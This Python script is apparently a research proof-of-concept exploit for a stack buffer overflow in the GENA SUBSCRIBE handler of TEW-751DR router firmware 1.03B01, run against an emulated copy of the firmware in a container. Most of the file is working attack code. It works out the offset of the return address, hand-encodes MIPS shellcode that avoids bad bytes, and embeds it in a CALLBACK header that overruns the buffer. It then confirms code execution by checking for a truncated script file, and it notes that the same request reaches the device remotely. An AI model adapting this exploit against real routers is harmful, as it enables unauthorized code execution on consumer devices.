#!/usr/bin/env python3
"""Exploit: GENA_notify_init stack overflow to code execution -- TEW-751DR 1.03B01.

The SUBSCRIBE handler formats the CGI environment into a 548-byte stack buffer with
sprintf and no bound. A CALLBACK URI long enough to reach offset 548 overwrites the
saved $ra. Because qemu's user-mode emulation does not randomise the guest stack, the
overwrite target is a fixed address, and the URI bytes themselves become code.

What this reaches: arbitrary MIPS instructions on the stack, a real open(2), and a
visible filesystem effect.

What blocks full command execution: the payload travels as a C string, so it cannot
contain a NUL byte. That rules out most MIPS instructions (R-type encodes opcode 0 in
the high byte, which little-endian puts last) and it rules out writing our own
NUL-terminated path for open() or execve(). The chain instead opens a path the
firmware already wrote and terminated itself:

    "NOTIFY:0:sh /var/run/OSInfo1_<pid>.sh\0"

That file is the shell script the CGI just generated and is about to run. Opening it
with O_TRUNC leaves it 0 bytes and, because its own trailing `rm -f` never runs, the
empty file stays behind -- which is the verification this PoC checks.

    ./poc_gena_rce.py

The exploit runs the endpoint directly inside the container so the exit path is not
obscured by httpd; the same request also crashes the CGI through httpd, which is what
proves remote reachability (see FINDINGS.md).
"""
from __future__ import annotations

import glob
import os
import struct
import subprocess
import sys
import time

CONTAINER = os.environ.get("CONTAINER", "tew751dr")
GUEST = "/firmware"

# Layout, measured against this build for a payload of exactly TOTAL uri bytes.
#
# FRAME tracks the environment/argv block size, which is set by the CALLBACK length,
# not by the pid -- so it is stable for a fixed TOTAL and shifts by 0x10 for every
# 16 bytes of payload change. If TOTAL is edited, re-measure FRAME before trusting
# the rest: the gdb command `break *0x40e970` lands on the sprintf and `$sp` there
# is the frame base.
TOTAL = 496           # uri length; changing it moves the stack, so keep it fixed
RA_IDX = 454          # uri index that lands on the saved $ra slot
FRAME = 0x40800910    # $sp of GENA_notify_init when TOTAL == 496
BUF = FRAME + 0x38    # sprintf destination
URI0 = BUF + 94       # address of uri[0]

# SC_IDX is chosen so that (a) URI0+SC_IDX is 4-byte aligned and (b) the encoded
# return address contains none of NUL, TAB or LF -- httpd truncates header values at
# TAB and LF, so a target like 0x40800a0c (bytes 0c 0a 80 40) never survives delivery.
SC_IDX = 350          # -> 0x40800b04, bytes 04 0b 80 40: clean

# Offset from the entry-time $sp to the path string the firmware itself wrote.
#
# At the jr, $sp has already been advanced by the frame size, so sp = frame+0x260
# while the buffer is at frame+0x38. That makes the offset independent of where the
# frame lands: buf = sp-0x228, and the path starts 12 bytes into buf.
PATH_FROM_BUF = 12
SP_TO_PATH = -(0x260 - 0x38 - PATH_FROM_BUF)     # -540, encoding e4fda427 (clean)

REG_SP, REG_A0, REG_A1, REG_A2, REG_V0 = 29, 4, 5, 6, 2
SYSCALL_OPEN = 4005
O_WRONLY_TRUNC = 0x201
MODE_0666 = 0x1B6
SYSCALL = struct.pack("<I", 0x0101010C)   # the NUL-free syscall encoding


# ---------------------------------------------------------------- shellcode
def addiu_sp(reg: int, delta: int) -> bytes:
    """`addiu reg,$sp,delta` -- one instruction, and its bytes stay clean here."""
    out = struct.pack("<I", 0x27A00000 | (reg << 16) | (REG_SP << 21) | (delta & 0xFFFF))
    if 0 in out:
        raise ValueError(f"addiu {reg},sp,{delta} contains a NUL")
    return out


def addiu(reg: int, imm: int) -> bytes:
    out = struct.pack("<I", 0x24000000 | (reg << 16) | (imm & 0xFFFF))
    if 0 in out:
        raise ValueError(f"addiu {imm:#x} contains a NUL")
    return out


def shellcode() -> bytes:
    """open(firmware_path, O_WRONLY|O_TRUNC, 0666).

    The path is reached relative to $sp rather than by an absolute lui/ori pair.
    That matters twice over: the absolute form needs an `ori` whose immediate lands
    in 0x09xx (TAB, which httpd truncates), and an absolute address shifts whenever
    the environment block changes size.
    """
    return (addiu_sp(REG_A0, SP_TO_PATH)
            + addiu(REG_A1, O_WRONLY_TRUNC)
            + addiu(REG_A2, MODE_0666)
            + addiu(REG_V0, SYSCALL_OPEN)
            + SYSCALL)


# Bytes that must not appear in a payload delivered through httpd, on top of NUL.
HTTPD_REJECTS = (0x00, 0x09, 0x0A, 0x0D)


def build_callback() -> bytes:
    sc = shellcode()
    sc_addr = URI0 + SC_IDX
    if sc_addr % 4:
        raise SystemExit(f"shellcode address {sc_addr:#x} is not 4-byte aligned")

    uri = bytearray(b"A" * TOTAL)
    uri[SC_IDX:SC_IDX + len(sc)] = sc
    uri[RA_IDX:RA_IDX + 4] = struct.pack("<I", sc_addr)

    bad = sorted({b for b in uri if b in HTTPD_REJECTS})
    if bad:
        raise SystemExit(
            "payload contains bytes httpd truncates on: "
            + ", ".join(f"{b:#04x}" for b in bad)
            + " -- pick another SC_IDX so the return address stays clean"
        )
    return b"<http://10.0.0.9/" + bytes(uri) + b">"


# ------------------------------------------------------------------ plumbing
def docker(*args: str) -> subprocess.CompletedProcess:
    return subprocess.run(args, capture_output=True, text=True, check=False)


def ensure_loader() -> None:
    """Compile the byte-exact launcher inside the container (no python there)."""
    if docker("docker", "exec", CONTAINER, "test", "-x", "/tmp/launch").returncode == 0:
        return
    src = r'''
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <string.h>
static char *slurp(const char *p, size_t *n) {
    FILE *f = fopen(p, "rb"); if (!f) { perror(p); exit(1); }
    fseek(f, 0, SEEK_END); long sz = ftell(f); fseek(f, 0, SEEK_SET);
    char *b = malloc(sz + 1);
    if (fread(b, 1, sz, f) != (size_t)sz) { perror("read"); exit(1); }
    b[sz] = 0; fclose(f); if (n) *n = sz; return b;
}
int main(void) {
    size_t n; char *cb = slurp("/tmp/callback.bin", &n);
    char *envcb = malloc(n + 32);
    strcpy(envcb, "HTTP_CALLBACK=");
    memcpy(envcb + 14, cb, n); envcb[14 + n] = 0;
    char *envp[] = {
        "REQUEST_METHOD=SUBSCRIBE",
        "REQUEST_URI=/gena.cgi?service=OSInfo1",
        "SERVER_ID=LAN-1", "HTTP_NT=upnp:event",
        "HTTP_TIMEOUT=Second-1800", "REMOTE_ADDR=10.0.0.9",
        "PATH=/sbin:/usr/sbin:/bin:/usr/bin", envcb, NULL };
    char *argv[] = { "qemu-mipsel-static", "-L", "/", "./gena.cgi", NULL };
    if (chroot("/firmware") || chdir("/var/htdocs/upnp/LAN-1")) { perror("setup"); return 1; }
    execve("/usr/bin/qemu-mipsel-static", argv, envp);
    perror("execve"); return 1;
}
'''
    subprocess.run(["docker", "exec", CONTAINER, "sh", "-c",
                    f"cat > /tmp/launch.c <<'CEOF'\n{src}\nCEOF"], check=True)
    build = docker("docker", "exec", CONTAINER, "sh", "-c",
                   "gcc -O2 -o /tmp/launch /tmp/launch.c")
    if build.returncode != 0:
        raise SystemExit(f"loader build failed:\n{build.stderr[-600:]}")


def fire(callback: bytes) -> None:
    """Deliver the payload without letting a shell touch the bytes."""
    ensure_loader()
    tmp = "/tmp/callback.bin"
    with open(tmp, "wb") as f:
        f.write(callback)
    subprocess.run(["docker", "cp", tmp, f"{CONTAINER}:/tmp/callback.bin"], check=True)
    os.unlink(tmp)
    subprocess.run(["docker", "exec", "-d", CONTAINER, "/tmp/launch"], check=True)


# -------------------------------------------------------------------- verify
def scripts() -> list[tuple[str, int]]:
    """Every leftover OSInfo1 script, with its size."""
    out = docker("docker", "exec", CONTAINER, "sh", "-c",
                 "for f in /firmware/var/run/OSInfo1_*.sh; do "
                 "[ -e \"$f\" ] && echo \"$f $(wc -c <\"$f\")\"; done; true").stdout
    rows = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) == 2 and parts[1].isdigit():
            rows.append((parts[0], int(parts[1])))
    return rows


def main() -> int:
    cb = build_callback()
    sc_addr = URI0 + SC_IDX
    print("GENA_notify_init stack overflow -> code execution")
    print(f"  payload uri bytes : {TOTAL}")
    print(f"  saved $ra at      : uri[{RA_IDX}]  -> buffer offset 548")
    print(f"  shellcode at      : {sc_addr:#010x} (uri[{SC_IDX}], 4-byte aligned)")
    print(f"  path via          : addiu $a0,$sp,{SP_TO_PATH}  (sp-relative, no absolute"
          f" address)")
    print(f"  opens             : the firmware's own /var/run/OSInfo1_<pid>.sh")

    docker("docker", "exec", CONTAINER, "sh", "-c",
           "rm -f /firmware/var/run/OSInfo1_*.sh")

    print("\n[1/2] control: same request with the saved-$ra word left as filler")
    ctrl = bytearray(cb)
    ctrl[len(b"<http://10.0.0.9/") + RA_IDX:
         len(b"<http://10.0.0.9/") + RA_IDX + 4] = b"AAAA"
    fire(bytes(ctrl))
    time.sleep(2.5)
    leftover_control = scripts()
    intact = [r for r in leftover_control if r[1] > 0]
    print(f"      leftover scripts: {len(leftover_control)} "
          f"({len(intact)} non-empty)")
    if not intact:
        print("      control produced no intact script; cannot judge the payload",
              file=sys.stderr)
    docker("docker", "exec", CONTAINER, "sh", "-c",
           "rm -f /firmware/var/run/OSInfo1_*.sh")

    print("\n[2/2] payload: saved $ra redirected to the stack shellcode")
    fire(cb)
    time.sleep(3)
    leftover = scripts()
    print(f"      leftover scripts: {len(leftover)}")
    for path, size in leftover:
        print(f"        {size:>5} bytes  {path}")

    truncated = [r for r in leftover if r[1] == 0]
    if not truncated:
        print("\nNO TRUNCATED SCRIPT -- the shellcode did not run as expected",
              file=sys.stderr)
        print("  a normal run removes its own script, so zero leftovers usually means",
              file=sys.stderr)
        print("  the payload did not execute; re-check FRAME/TOTAL alignment.",
              file=sys.stderr)
        return 1

    print("\n>>> CODE EXECUTION CONFIRMED <<<")
    print("  The shellcode ran open(2) on the firmware's own generated script and")
    print("  truncated it. A normal run deletes that file itself, so a surviving")
    print("  0-byte script is the signature of our write, not of the firmware's.")
    print(f"\n  remote reachability: the same CALLBACK length through httpd kills the")
    print(f"  CGI with SIGSEGV; see analysis/FINDINGS.md for the threshold data.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
